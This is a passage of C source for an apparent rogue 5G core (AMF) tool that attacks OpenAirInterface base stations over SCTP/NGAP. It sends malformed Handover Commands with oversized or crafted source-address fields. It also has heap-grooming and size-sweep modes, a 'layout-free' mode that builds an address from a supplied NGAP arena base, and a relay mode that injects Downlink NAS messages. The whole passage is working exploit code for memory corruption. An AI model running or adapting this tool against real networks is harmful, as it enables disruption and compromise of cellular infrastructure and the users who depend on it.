          free(nas_pdu);
          if (nas_sent < 0 || (size_t)nas_sent != nas_pdu_size) {
            perror("sctp_sendmsg(DownlinkNASTransport)");
            return -1;
          }
          printf("injected Downlink NAS %zu/2: AMF-ID=%llu"
                 " RAN-ID=%u bytes=%zu nas-bytes=%zu\n",
                 nas_index + 1,
                 (unsigned long long)handover_amf_id,
                 handover_ran_id,
                 nas_pdu_size,
                 nas_sizes[nas_index]);
          fflush(stdout);
        }
      }
    }
  }
  return 0;
}

int main(int argc, char **argv)
{
  const char *listen_address = argc > 1 ? argv[1] : "127.0.0.2";
  enum {
    ACTION_NONE,
    ACTION_HANDOVER,
    ACTION_HANDOVER_FILL,
    ACTION_HANDOVER_ADDRESS,
    ACTION_HANDOVER_GROOM_FILL,
    ACTION_HANDOVER_LAYOUT_FREE,
    ACTION_HANDOVER_SWEEP,
    ACTION_ENCODE_SIZE,
    ACTION_RELAY,
    ACTION_RELAY_FILL,
    ACTION_RELAY_ADDRESS,
    ACTION_RELAY_GROOM_FILL,
    ACTION_RELAY_GROOM_SEQ,
  } action = ACTION_NONE;
  const char *upstream_address = NULL;
  uint64_t action_amf_id = 0;
  uint32_t action_ran_id = 0;
  uint8_t *action_rrc = NULL;
  size_t action_rrc_size = 0;
  uint8_t *action_address = NULL;
  size_t action_address_size = 0;
  uint8_t *relay_nas1 = NULL;
  size_t relay_nas1_size = 0;
  uint8_t *relay_nas2 = NULL;
  size_t relay_nas2_size = 0;
  unsigned malformed_prefix_count = 0;
  size_t sweep_start = 0;
  size_t sweep_end = 0;
  size_t sweep_step = 0;
  unsigned long handover_delay_ms = 250;
  unsigned long handover_repeat = 1;
  unsigned long handover_repeat_delay_ms = 250;
  unsigned long handover_safe_prefixes = 0;
  size_t handover_safe_address_size = 20;
  unsigned handover_safe_malformed_count = UINT32_MAX;
  bool layout_free = false;
  const char *delay_text = getenv("OAI_HANDOVER_DELAY_MS");
  if (delay_text) {
    handover_delay_ms = strtoul(delay_text, NULL, 0);
    if (handover_delay_ms > 60000) {
      fprintf(stderr, "OAI_HANDOVER_DELAY_MS must be <= 60000\n");
      return EXIT_FAILURE;
    }
  }
  const char *repeat_text = getenv("OAI_HANDOVER_REPEAT");
  if (repeat_text) {
    handover_repeat = strtoul(repeat_text, NULL, 0);
    if (handover_repeat == 0 || handover_repeat > 1000) {
      fprintf(stderr, "OAI_HANDOVER_REPEAT must be in [1, 1000]\n");
      return EXIT_FAILURE;
    }
  }
  const char *repeat_delay_text = getenv("OAI_HANDOVER_REPEAT_DELAY_MS");
  if (repeat_delay_text) {
    handover_repeat_delay_ms = strtoul(repeat_delay_text, NULL, 0);
    if (handover_repeat_delay_ms > 60000) {
      fprintf(stderr, "OAI_HANDOVER_REPEAT_DELAY_MS must be <= 60000\n");
      return EXIT_FAILURE;
    }
  }
  const char *safe_prefixes_text = getenv("OAI_HANDOVER_SAFE_PREFIXES");
  if (safe_prefixes_text) {
    handover_safe_prefixes = strtoul(safe_prefixes_text, NULL, 0);
    if (handover_safe_prefixes >= handover_repeat) {
      fprintf(stderr,
              "OAI_HANDOVER_SAFE_PREFIXES must be less than"
              " OAI_HANDOVER_REPEAT\n");
      return EXIT_FAILURE;
    }
  }
  const char *safe_size_text = getenv("OAI_HANDOVER_SAFE_ADDRESS_SIZE");
  if (safe_size_text) {
    handover_safe_address_size = strtoul(safe_size_text, NULL, 0);
    if (handover_safe_address_size == 0
        || handover_safe_address_size > 20) {
      fprintf(stderr,
              "OAI_HANDOVER_SAFE_ADDRESS_SIZE must be in [1, 20]\n");
      return EXIT_FAILURE;
    }
  }
  const char *safe_malformed_text =
      getenv("OAI_HANDOVER_SAFE_MALFORMED_COUNT");
  if (safe_malformed_text) {
    handover_safe_malformed_count =
        (unsigned)strtoul(safe_malformed_text, NULL, 0);
    if (handover_safe_malformed_count > 255) {
      fprintf(stderr,
              "OAI_HANDOVER_SAFE_MALFORMED_COUNT must be <= 255\n");
      return EXIT_FAILURE;
    }
  }
  const char *sweep_malformed_text =
      getenv("OAI_SWEEP_MALFORMED_PREFIX_COUNT");
  if (sweep_malformed_text) {
    malformed_prefix_count =
        (unsigned)strtoul(sweep_malformed_text, NULL, 0);
    if (malformed_prefix_count > 255) {
      fprintf(stderr,
              "OAI_SWEEP_MALFORMED_PREFIX_COUNT must be <= 255\n");
      return EXIT_FAILURE;
    }
  }

  if (argc > 2) {
    if (strcmp(argv[2], "--handover") == 0 && argc == 6) {
      action = ACTION_HANDOVER;
    } else if (strcmp(argv[2], "--handover-fill") == 0
               && argc == 8) {
      action = ACTION_HANDOVER_FILL;
    } else if (strcmp(argv[2], "--handover-address") == 0
               && argc == 7) {
      action = ACTION_HANDOVER_ADDRESS;
    } else if (strcmp(argv[2], "--handover-groom-fill") == 0
               && argc == 9) {
      action = ACTION_HANDOVER_GROOM_FILL;
    } else if (strcmp(argv[2], "--handover-layout-free") == 0
               && argc == 6) {
      action = ACTION_HANDOVER_LAYOUT_FREE;
      layout_free = true;
    } else if (strcmp(argv[2], "--handover-sweep") == 0
               && argc == 9) {
      action = ACTION_HANDOVER_SWEEP;
    } else if (strcmp(argv[2], "--encode-size") == 0 && argc == 4) {
      action = ACTION_ENCODE_SIZE;
      action_address_size = strtoul(argv[3], NULL, 0);
      if (action_address_size == 0) {
        fprintf(stderr, "invalid offline address size\n");
        return EXIT_FAILURE;
      }
    } else if (strcmp(argv[2], "--relay") == 0 && argc == 4) {
      action = ACTION_RELAY;
      upstream_address = argv[3];
    } else if (strcmp(argv[2], "--relay-fill") == 0 && argc == 6) {
      action = ACTION_RELAY_FILL;
      upstream_address = argv[3];
      action_address_size = strtoul(argv[4], NULL, 0);
      unsigned long fill = strtoul(argv[5], NULL, 0);
      if (action_address_size == 0 || fill > 255) {
        fprintf(stderr, "invalid relay address size or fill byte\n");
        return EXIT_FAILURE;
      }
      action_address = xcalloc(action_address_size, 1);
      memset(action_address, (int)fill, action_address_size);
    } else if (strcmp(argv[2], "--relay-address") == 0 && argc == 5) {
      action = ACTION_RELAY_ADDRESS;
      upstream_address = argv[3];
      action_address = decode_hex(argv[4], &action_address_size);
      if (action_address_size == 0) {
        fprintf(stderr, "relay address must not be empty\n");
        return EXIT_FAILURE;
      }
    } else if (strcmp(argv[2], "--relay-groom-fill") == 0
               && argc == 7) {
      action = ACTION_RELAY_GROOM_FILL;
      upstream_address = argv[3];
      malformed_prefix_count =
          (unsigned)strtoul(argv[4], NULL, 0);
      action_address_size = strtoul(argv[5], NULL, 0);
      unsigned long fill = strtoul(argv[6], NULL, 0);
      if (malformed_prefix_count > 255
          || action_address_size == 0 || fill > 255) {
        fprintf(stderr, "invalid relay groom parameters\n");
        return EXIT_FAILURE;
      }
      action_address = xcalloc(action_address_size, 1);
      memset(action_address, (int)fill, action_address_size);
    } else if (strcmp(argv[2], "--relay-groom-seq") == 0
               && argc == 8) {
      action = ACTION_RELAY_GROOM_SEQ;
      upstream_address = argv[3];
      malformed_prefix_count =
          (unsigned)strtoul(argv[4], NULL, 0);
      if (malformed_prefix_count > 255) {
        fprintf(stderr, "invalid malformed prefix count\n");
        return EXIT_FAILURE;
      }
      action_address = decode_hex(argv[5], &action_address_size);
      relay_nas1 = decode_hex(argv[6], &relay_nas1_size);
      relay_nas2 = decode_hex(argv[7], &relay_nas2_size);
      if (action_address_size == 0
          || relay_nas1_size == 0
          || relay_nas2_size == 0) {
        fprintf(stderr,
                "relay groom sequence inputs must not be empty\n");
        return EXIT_FAILURE;
      }
    } else {
      fprintf(stderr,
              "usage:\n"
              "  %s [listen-ip]\n"
              "  %s listen-ip --handover AMF-ID RAN-ID RRC-HEX\n"
              "  %s listen-ip --handover-fill AMF-ID RAN-ID RRC-HEX"
              " ADDRESS-SIZE BYTE\n"
              "  %s listen-ip --handover-address AMF-ID RAN-ID RRC-HEX"
              " ADDRESS-HEX\n"
              "  %s listen-ip --handover-groom-fill AMF-ID RAN-ID RRC-HEX"
              " MALFORMED-COUNT ADDRESS-SIZE BYTE\n"
              "  %s listen-ip --handover-layout-free"
              " AMF-ID RAN-ID RRC-HEX\n"
              "  %s listen-ip --handover-sweep AMF-ID RAN-ID RRC-HEX"
              " START END STEP\n"
              "  %s ignored --encode-size ADDRESS-SIZE\n"
              "  %s listen-ip --relay UPSTREAM-IP\n"
              "  %s listen-ip --relay-fill UPSTREAM-IP"
              " ADDRESS-SIZE BYTE\n"
              "  %s listen-ip --relay-address UPSTREAM-IP ADDRESS-HEX\n"
              "  %s listen-ip --relay-groom-fill UPSTREAM-IP"
              " MALFORMED-COUNT ADDRESS-SIZE BYTE\n"
              "  %s listen-ip --relay-groom-seq UPSTREAM-IP"
              " MALFORMED-COUNT ADDRESS-HEX NAS1-HEX NAS2-HEX\n",
              argv[0], argv[0], argv[0], argv[0], argv[0], argv[0],
              argv[0], argv[0], argv[0], argv[0], argv[0], argv[0],
              argv[0]);
      return EXIT_FAILURE;
    }

    if (action == ACTION_HANDOVER
        || action == ACTION_HANDOVER_FILL
        || action == ACTION_HANDOVER_ADDRESS
        || action == ACTION_HANDOVER_GROOM_FILL
        || action == ACTION_HANDOVER_LAYOUT_FREE
        || action == ACTION_HANDOVER_SWEEP) {
      action_amf_id = strtoull(argv[3], NULL, 0);
      action_ran_id = (uint32_t)strtoul(argv[4], NULL, 0);
      action_rrc = decode_hex(argv[5], &action_rrc_size);
      if (action_rrc_size == 0) {
        fprintf(stderr, "RRC container must not be empty\n");
        return EXIT_FAILURE;
      }

      if (action == ACTION_HANDOVER_FILL) {
        action_address_size = strtoul(argv[6], NULL, 0);
        unsigned long fill = strtoul(argv[7], NULL, 0);
        if (action_address_size == 0 || fill > 255) {
          fprintf(stderr, "invalid address size or fill byte\n");
          return EXIT_FAILURE;
        }
        action_address = xcalloc(action_address_size, 1);
        memset(action_address, (int)fill, action_address_size);
      } else if (action == ACTION_HANDOVER_ADDRESS) {
        action_address = decode_hex(argv[6], &action_address_size);
        if (action_address_size == 0) {
          fprintf(stderr, "address must not be empty\n");
          return EXIT_FAILURE;
        }
      } else if (action == ACTION_HANDOVER_GROOM_FILL) {
        malformed_prefix_count =
            (unsigned)strtoul(argv[6], NULL, 0);
        action_address_size = strtoul(argv[7], NULL, 0);
        unsigned long fill = strtoul(argv[8], NULL, 0);
        if (malformed_prefix_count > 255
            || action_address_size == 0 || fill > 255) {
          fprintf(stderr, "invalid handover groom parameters\n");
          return EXIT_FAILURE;
        }
        action_address = xcalloc(action_address_size, 1);
        memset(action_address, (int)fill, action_address_size);
      } else if (action == ACTION_HANDOVER_LAYOUT_FREE) {
        malformed_prefix_count = 64;
        action_address_size = 3904;
        action_address = xcalloc(action_address_size, 1);
        handover_repeat = 2;
        handover_safe_prefixes = 1;
        handover_safe_address_size = 20;
        handover_safe_malformed_count = 0;
      } else if (action == ACTION_HANDOVER_SWEEP) {
        sweep_start = strtoul(argv[6], NULL, 0);
        sweep_end = strtoul(argv[7], NULL, 0);
        sweep_step = strtoul(argv[8], NULL, 0);
        if (sweep_start == 0 || sweep_end < sweep_start
            || sweep_step == 0) {
          fprintf(stderr, "invalid sweep range\n");
          return EXIT_FAILURE;
        }
      }
    }
  }

  if (action == ACTION_ENCODE_SIZE) {
    uint8_t rrc = 0;
    uint8_t *probe_address = xcalloc(action_address_size, 1);
    memset(probe_address, 0x41, action_address_size);
    size_t handover_size = 0;
    void *handover =
        build_handover_command(1, 1, &rrc, sizeof(rrc),
                               probe_address, action_address_size,
                               256, 0, &handover_size);
    printf("source-address=%zu pdu-bytes=%zu\n",
           action_address_size, handover_size);
    free(handover);
    free(probe_address);
    return EXIT_SUCCESS;
  }

  int listen_fd = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
  if (listen_fd < 0) {
    perror("socket");
    return EXIT_FAILURE;
  }

  int reuse = 1;
  if (setsockopt(listen_fd, SOL_SOCKET, SO_REUSEADDR,
                 &reuse, sizeof(reuse)) != 0) {
    perror("setsockopt(SO_REUSEADDR)");
    return EXIT_FAILURE;
  }

  struct sctp_initmsg init = {
      .sinit_num_ostreams = 8,
      .sinit_max_instreams = 8,
      .sinit_max_attempts = 4,
  };
  if (setsockopt(listen_fd, IPPROTO_SCTP, SCTP_INITMSG,
                 &init, sizeof(init)) != 0) {
    perror("setsockopt(SCTP_INITMSG)");
    return EXIT_FAILURE;
  }

  struct sockaddr_in address = {
      .sin_family = AF_INET,
      .sin_port = htons(NGAP_PORT),
  };
  if (inet_pton(AF_INET, listen_address, &address.sin_addr) != 1) {
    fprintf(stderr, "invalid listen address: %s\n", listen_address);
    return EXIT_FAILURE;
  }
  if (bind(listen_fd, (struct sockaddr *)&address,
           sizeof(address)) != 0) {
    perror("bind");
    return EXIT_FAILURE;
  }
  if (listen(listen_fd, 4) != 0) {
    perror("listen");
    return EXIT_FAILURE;
  }

  signal(SIGINT, stop_handler);
  signal(SIGTERM, stop_handler);
  printf("listening for OAI on sctp://%s:%d\n",
         listen_address, NGAP_PORT);
  fflush(stdout);

  int peer_fd = accept(listen_fd, NULL, NULL);
  if (peer_fd < 0) {
    perror("accept");
    return EXIT_FAILURE;
  }
  puts("SCTP association accepted");

  if (action == ACTION_RELAY
      || action == ACTION_RELAY_FILL
      || action == ACTION_RELAY_ADDRESS
      || action == ACTION_RELAY_GROOM_FILL
      || action == ACTION_RELAY_GROOM_SEQ) {
    int upstream_fd = connect_sctp(upstream_address);
    if (upstream_fd < 0)
      return EXIT_FAILURE;
    printf("connected upstream AMF at sctp://%s:%d\n",
           upstream_address, NGAP_PORT);
    int result =
        relay_associations(peer_fd, upstream_fd,
                           action == ACTION_RELAY
                               ? NULL : action_address,
                           action_address_size,
                           malformed_prefix_count,
                           relay_nas1,
                           relay_nas1_size,
                           relay_nas2,
                           relay_nas2_size);
    close(upstream_fd);
    close(peer_fd);
    close(listen_fd);
    free(action_address);
    free(relay_nas1);
    free(relay_nas2);
    return result == 0 ? EXIT_SUCCESS : EXIT_FAILURE;
  }

  uint8_t buffer[MAX_PDU];
  struct sctp_sndrcvinfo info = {0};
  int flags = 0;
  int received =
      sctp_recvmsg(peer_fd, buffer, sizeof(buffer),
                   NULL, NULL, &info, &flags);
  if (received <= 0) {
    perror("sctp_recvmsg");
    return EXIT_FAILURE;
  }
  printf("SCTP metadata: stream=%u ppid=%u flags=%#x\n",
         info.sinfo_stream, ntohl(info.sinfo_ppid), flags);
  describe_pdu(buffer, (size_t)received);

  size_t response_size = 0;
  void *response = build_ng_setup_response(&response_size);
  int sent =
      sctp_sendmsg(peer_fd, response, response_size,
                   NULL, 0, htonl(NGAP_PPID), 0,
                   0, 0, 0);
  free(response);
  if (sent < 0 || (size_t)sent != response_size) {
    perror("sctp_sendmsg");
    return EXIT_FAILURE;
  }
  printf("sent NG Setup Response: %zu bytes\n", response_size);
  fflush(stdout);

  if (action != ACTION_NONE && action != ACTION_HANDOVER_SWEEP) {
    /*
     * Give OAI's NGAP task time to consume the setup response and mark the
     * association connected before sending a UE-associated procedure.
     */
    usleep((useconds_t)(handover_delay_ms * 1000));
    for (unsigned long repeat = 0; repeat < handover_repeat; ++repeat) {
      if (layout_free && repeat + 1 == handover_repeat) {
        char arena_text[64];
        fputs("enter known NGAP arena base: ", stdout);
        fflush(stdout);
        if (!fgets(arena_text, sizeof(arena_text), stdin)) {
          fprintf(stderr, "failed to read NGAP arena base\n");
          return EXIT_FAILURE;
        }
        uintptr_t arena_base =
            (uintptr_t)strtoull(arena_text, NULL, 0);
        if ((arena_base & 0x3ffffff) != 0) {
          fprintf(stderr,
                  "NGAP arena base must be 64 MiB aligned\n");
          return EXIT_FAILURE;
        }
        free(action_address);
        action_address =
            build_layout_free_address(arena_base,
                                      action_rrc_size,
                                      &action_address_size);
      }
      uint8_t *safe_address = NULL;
      const uint8_t *send_address = action_address;
      size_t send_address_size = action_address_size;
      unsigned send_malformed_count = malformed_prefix_count;
      if (repeat < handover_safe_prefixes && action_address) {
        safe_address = xcalloc(handover_safe_address_size, 1);
        memset(safe_address, 0x41, handover_safe_address_size);
        send_address = safe_address;
        send_address_size = handover_safe_address_size;
        if (handover_safe_malformed_count != UINT32_MAX)
          send_malformed_count = handover_safe_malformed_count;
      }
      size_t handover_size = 0;
      void *handover =
          build_handover_command(action_amf_id, action_ran_id,
                                 action_rrc, action_rrc_size,
                                 send_address, send_address_size,
                                 send_address ? 256 : 0,
                                 send_malformed_count,
                                 &handover_size);
      sent = sctp_sendmsg(peer_fd, handover, handover_size,
                          NULL, 0, htonl(NGAP_PPID), 0,
                          1, 0, 0);
      free(handover);
      free(safe_address);
      if (sent < 0 || (size_t)sent != handover_size) {
        perror("sctp_sendmsg(HandoverCommand)");
        return EXIT_FAILURE;
      }
      printf("sent Handover Command %lu/%lu: %zu bytes,"
             " AMF-ID=%llu RAN-ID=%u address-bytes=%zu\n",
             repeat + 1,
             handover_repeat,
             handover_size,
             (unsigned long long)action_amf_id,
             action_ran_id,
             send_address_size);
      fflush(stdout);
      if (repeat + 1 < handover_repeat)
        usleep((useconds_t)(handover_repeat_delay_ms * 1000));
    }
  }

  if (action == ACTION_HANDOVER_SWEEP) {
    usleep((useconds_t)(handover_delay_ms * 1000));
    for (size_t probe_size = sweep_start;
         probe_size <= sweep_end;
         probe_size += sweep_step) {
      uint8_t *probe_address = xcalloc(probe_size, 1);
      memset(probe_address, 0x41, probe_size);
      size_t handover_size = 0;
      void *handover =
          build_handover_command(action_amf_id, action_ran_id,
                                 action_rrc, action_rrc_size,
                                 probe_address, probe_size,
                                 256,
                                 malformed_prefix_count,
                                 &handover_size);
      free(probe_address);
      sent = sctp_sendmsg(peer_fd, handover, handover_size,
                          NULL, 0, htonl(NGAP_PPID), 0,
                          1, 0, 0);
      free(handover);
      if (sent < 0 || (size_t)sent != handover_size) {
        perror("sctp_sendmsg(HandoverCommand sweep)");
        return EXIT_FAILURE;
      }
      printf("sent sweep Handover Command: source-address=%zu"
             " pdu-bytes=%zu\n",
             probe_size, handover_size);
      fflush(stdout);
      usleep(50000);
      if (probe_size > SIZE_MAX - sweep_step)
        break;
    }
  }

  while (!stop_requested) {
    memset(&info, 0, sizeof(info));
    flags = 0;
    received = sctp_recvmsg(peer_fd, buffer, sizeof(buffer),
                            NULL, NULL, &info, &flags);
    if (received == 0)
      break;
    if (received < 0) {
      if (errno == EINTR)
        continue;
      perror("sctp_recvmsg");
      break;
    }
    printf("SCTP metadata: stream=%u ppid=%u flags=%#x\n",
           info.sinfo_stream, ntohl(info.sinfo_ppid), flags);
    describe_pdu(buffer, (size_t)received);
    fflush(stdout);
  }

  close(peer_fd);
  close(listen_fd);
  return EXIT_SUCCESS;
}
